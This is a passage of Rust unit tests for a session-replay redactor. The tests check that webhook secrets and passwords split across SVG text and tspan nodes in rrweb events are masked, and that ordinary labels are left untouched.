                            text(15, " ok"),
                        ],
                    )],
                )],
            );
            assert!(!out.contains("SVGQ9r8") && !out.contains("whsec_"), "{out}");
            assert_eq!(masks(&out), 1, "{out}");
            assert_eq!(r.count(), 1);
        }
        // A plain label split the same way stays as it was.
        let mut r = Redactor::new();
        let out = redacted(
            &mut r,
            vec![svg(
                11,
                "text",
                json!({}),
                vec![
                    text(12, "Total "),
                    svg(13, "tspan", json!({}), vec![text(14, "42 EUR")]),
                ],
            )],
        );
        assert!(out.contains("\"Total \"") && out.contains("\"42 EUR\""), "{out}");
        assert_eq!(r.count(), 0);
    }

    #[test]
    fn a_token_split_by_a_tspan_in_an_svg_text_added_is_masked() {
        // rrweb lists the subtree flat, one add per node; here not in the
        // page's order, which the nextIds give.
        let svg_node = |id: u64, tag: &str| svg(id, tag, json!({}), vec![]);
        let adds = vec![
            add(4, None, svg_node(20, "svg")),
            add(20, None, svg_node(21, "text")),
            add(21, None, svg_node(23, "tspan")),
            add(23, None, text(24, WHSEC[1])),
            add(21, Some(23), text(22, WHSEC[0])),
        ];
        let mut r = Redactor::new();
        let mut page = ReplayPage::new();
        r.redact_replay_event(&mut page, snapshot(vec![])).expect("kept");
        let out = r
            .redact_replay_event(&mut page, mutation(adds))
            .expect("kept")
            .to_string();
        assert!(!out.contains("SVGQ9r8") && !out.contains("whsec_"), "{out}");
        assert_eq!(masks(&out), 1, "{out}");
        assert_eq!(r.count(), 1);
        // The first in the page's order holds it: node 22, before the tspan.
        let event: Value = serde_json::from_str(&out).unwrap();
        let text_of = |id: u64| {
            event["data"]["adds"]
                .as_array()
                .unwrap()
                .iter()
                .find(|a| a["node"]["id"] == id)
                .map(|a| a["node"]["textContent"].as_str().unwrap().to_owned())
                .unwrap()
        };
        assert!(text_of(22).contains(crate::redact::MASK), "{out}");
        assert_eq!(text_of(24), "");
        // A label added the same way stays as it was.
        let adds = vec![
            add(4, None, svg_node(30, "text")),
            add(30, None, text(31, "Total ")),
            add(30, None, svg_node(32, "tspan")),
            add(32, None, text(33, "42 EUR")),
        ];
        let mut r = Redactor::new();
        let mut page = ReplayPage::new();
        r.redact_replay_event(&mut page, snapshot(vec![])).expect("kept");
        let out = r
            .redact_replay_event(&mut page, mutation(adds))
            .expect("kept")
            .to_string();
        assert!(out.contains("\"Total \"") && out.contains("\"42 EUR\""), "{out}");
        assert_eq!(r.count(), 0);
    }

    /// A mutation that removes, adds and changes text.
    fn change(removes: Value, adds: Vec<Value>, texts: Value, at: u64) -> Value {
        json!({"type": 3, "timestamp": at, "data": {"source": 0, "adds": adds,
            "removes": removes, "texts": texts, "attributes": []}})
    }

    /// The events of `events`, after a snapshot of `body`, redacted, as one
    /// text.
    fn replayed(body: Vec<Value>, events: Vec<Value>) -> String {
        let mut r = Redactor::new();
        let mut page = ReplayPage::new();
        let mut out = vec![r.redact_replay_event(&mut page, snapshot(body)).expect("kept")];
        for event in events {
            out.push(r.redact_replay_event(&mut page, event).expect("kept"));
        }
        serde_json::to_string(&out).unwrap()
    }

    /// What [`replayed`] gives after the snapshot.
    fn later(out: &str) -> String {
        let events: Vec<Value> = serde_json::from_str(out).unwrap();
        serde_json::to_string(&events[1..]).unwrap()
    }

    /// An SVG with one `<text>` (21) holding `children`.
    fn label(children: Vec<Value>) -> Vec<Value> {
        vec![svg(
            20,
            "svg",
            json!({}),
            vec![svg(21, "text", json!({}), children)],
        )]
    }

    fn tspan(id: u64, children: Vec<Value>) -> Value {
        svg(id, "tspan", json!({}), children)
    }

    fn shows_no_whsec(out: &str) {
        for piece in ["whsec_", "SVGQ9r8", "GQ9r8GKY", "qrTwj", "LPZIo2La"] {
            assert!(!out.contains(piece), "{piece} in {out}");
        }
    }

    #[test]
    fn a_token_split_by_tspans_a_script_puts_in_a_text_on_the_page_is_masked() {
        // A D3 relabel: the old tspan goes, two new ones come in one tick,
        // listed against the page's order.
        let out = replayed(
            label(vec![tspan(22, vec![text(23, "old")])]),
            vec![change(
                json!([{"parentId": 21, "id": 22}]),
                vec![
                    add(21, None, tspan(33, vec![])),
                    add(33, None, text(34, WHSEC[1])),
                    add(21, Some(33), tspan(31, vec![])),
                    add(31, None, text(32, WHSEC[0])),
                ],
                json!([]),
                2000,
            )],
        );
        shows_no_whsec(&out);
        assert_eq!(masks(&out), 1, "{out}");
        // The first in the page's order holds it.
        let events: Value = serde_json::from_str(&out).unwrap();
        let adds = events[1]["data"]["adds"].as_array().unwrap();
        let text_of =
            |id: u64| adds.iter().find(|a| a["node"]["id"] == id).unwrap()["node"]["textContent"].clone();
        assert!(
            text_of(32).as_str().unwrap().contains(crate::redact::MASK),
            "{out}"
        );
        assert_eq!(text_of(34), "");
        // A tspan added after a text node already there: that node is
        // changed to hold it all.
        let out = replayed(
            label(vec![text(22, WHSEC[0])]),
            vec![change(
                json!([]),
                vec![
                    add(21, None, tspan(31, vec![])),
                    add(31, None, text(32, WHSEC[1])),
                ],
                json!([]),
                2000,
            )],
        );
        shows_no_whsec(&later(&out));
        let events: Value = serde_json::from_str(&out).unwrap();
        let texts = events[1]["data"]["texts"].as_array().unwrap();
        assert_eq!(texts.len(), 1, "{out}");
        assert_eq!(texts[0]["id"], 22);
        assert!(texts[0]["value"].as_str().unwrap().contains(crate::redact::MASK));
        // A plain label relabelled the same way stays as it was.
        let out = replayed(
            label(vec![text(22, "Total ")]),
            vec![change(
                json!([]),
                vec![
                    add(21, None, tspan(31, vec![])),
                    add(31, None, text(32, "42 EUR")),
                ],
                json!([]),
                2000,
            )],
        );
        assert!(out.contains("\"Total \"") && out.contains("\"42 EUR\""), "{out}");
        assert!(out.contains("\"texts\":[]"), "{out}");
    }

    #[test]
    fn a_token_typed_out_into_an_svg_text_shows_none_of_it() {
        // A tspan a frame.
        let frames = ["whs", "ec_SV", "GQ9r8GKY", "qrTwjUPD8I", "LPZIo2La"];
        let events = frames
            .iter()
            .enumerate()
            .map(|(k, piece)| {
                let id = 40 + 2 * k as u64;
                change(
                    json!([]),
                    vec![
                        add(21, None, tspan(id, vec![])),
                        add(id, None, text(id + 1, piece)),
                    ],
                    json!([]),
                    2000 + 50 * k as u64,
                )
            })
            .collect();
        let out = replayed(label(vec![]), events);
        for piece in &frames[1..] {
            assert!(!out.contains(piece), "{piece} in {out}");
        }
        // One text node, changed a few letters at a time.
        let typed = WHSEC.concat();
        let events = (1..=typed.len())
            .step_by(4)
            .chain([typed.len()])
            .enumerate()
            .map(|(k, end)| {
                change(
                    json!([]),
                    vec![],
                    json!([{"id": 24, "value": &typed[..end]}]),
                    2000 + 50 * k as u64,
                )
            })
            .collect();
        let out = replayed(label(vec![tspan(23, vec![text(24, "")])]), events);
        assert!(!out.contains("whsec_"), "{out}");
    }

    #[test]
    fn a_text_change_in_a_tspan_is_read_with_its_whole_text() {
        let out = replayed(
            label(vec![text(22, WHSEC[0]), tspan(23, vec![text(24, "x")])]),
            vec![change(
                json!([]),
                vec![],
                json!([{"id": 24, "value": WHSEC[1]}]),
                2000,
            )],
        );
        shows_no_whsec(&later(&out));
        let events: Value = serde_json::from_str(&out).unwrap();
        let texts = events[1]["data"]["texts"].as_array().unwrap();
        let value_of = |id: u64| texts.iter().find(|t| t["id"] == id).unwrap()["value"].clone();
        assert!(
            value_of(22).as_str().unwrap().contains(crate::redact::MASK),
            "{out}"
        );
        assert_eq!(value_of(24), "");
        // A node removed between two pieces joins them.
        let out = replayed(
            label(vec![
                text(22, WHSEC[0]),
                tspan(23, vec![text(24, " - ")]),
                text(25, WHSEC[1]),
            ]),
            vec![change(
                json!([{"parentId": 21, "id": 23}]),
                vec![],
                json!([]),
                2000,
            )],
        );
        let events: Value = serde_json::from_str(&out).unwrap();
        let texts = events[1]["data"]["texts"].as_array().unwrap();
        assert_eq!(texts.len(), 2, "{out}");
        assert!(
            texts
                .iter()
                .all(|t| !t["value"].as_str().unwrap().contains("SVGQ9r8")),
            "{out}"
        );
    }

    #[test]
    fn a_label_wrapped_into_tspans_is_read_whole() {
        let out = replayed(
            label(vec![]),
            vec![change(
                json!([]),
                vec![
                    add(21, Some(33), tspan(31, vec![])),
                    add(31, None, text(32, "password:")),
                    add(21, None, tspan(33, vec![])),
                    add(33, None, text(34, "Hunter2Correct!x")),
                ],
                json!([]),
                2000,
            )],
        );
        assert!(!out.contains("Hunter2"), "{out}");
        // Text in a marked tspan stays masked: it is not read with the rest.
        let marked = svg(
            23,
            "tspan",
            json!({"data-stepcast-mask": ""}),
            vec![text(24, "Project Falcon")],
        );
        let out = replayed(
            label(vec![text(22, "x"), marked]),
            vec![change(
                json!([]),
                vec![add(21, Some(23), text(26, WHSEC[1]))],
                json!([{"id": 22, "value": WHSEC[0]}]),
                2000,
            )],
        );
        shows_no_whsec(&later(&out));
        assert!(!out.contains("Falcon"), "{out}");
    }
}
